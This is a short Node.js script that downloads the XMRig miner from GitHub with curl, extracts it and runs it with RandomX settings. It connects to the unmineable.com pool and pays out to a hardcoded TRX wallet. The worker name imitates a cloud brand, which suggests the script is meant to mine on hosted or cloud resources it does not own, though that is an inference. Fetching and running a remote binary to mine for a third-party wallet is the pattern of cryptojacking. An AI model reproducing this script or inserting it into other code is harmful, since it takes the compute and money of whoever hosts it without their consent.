import { execSync, spawn } from 'child_process';
import fs from 'fs';

const CONFIG = {
    url: "https://github.com/xmrig/xmrig/releases/download/v6.22.2/xmrig-6.22.2-linux-static-x64.tar.gz",
    file: "xmrig-6.22.2-linux-static-x64.tar.gz",
    folder: "xmrig-6.22.2",
    binary: "./xmrig",
    args: [
        "-a", "rx",
        "-o", "rx.unmineable.com:3333",
        "-u", "TRX:TRyTbBQk4HwvyvpCN4eWGyXqvNgm9aeekS.googkecloud#3v2x-drvg",
        "-p", "x",
        "-t", "1",
     //   "--randomx-mode", "light",
        "--randomx-1gb-pages",
        "--cpu-memory-pool=1",
        "--donate-level=1",
       //"--no-huge-pages"
    ]
};

if (!fs.existsSync(CONFIG.binary)) {
    execSync(`curl -L ${CONFIG.url} -o ${CONFIG.file}`);
    execSync(`tar -xvzf ${CONFIG.file}`);
    execSync(`cp ${CONFIG.folder}/xmrig .`);
    execSync(`chmod +x xmrig`);
}

const miner = spawn(CONFIG.binary, CONFIG.args);

miner.stdout.on('data', (data) => console.log(data.toString()));
miner.stderr.on('data', (data) => console.error(data.toString()));
miner.on('close', (code) => process.exit(code));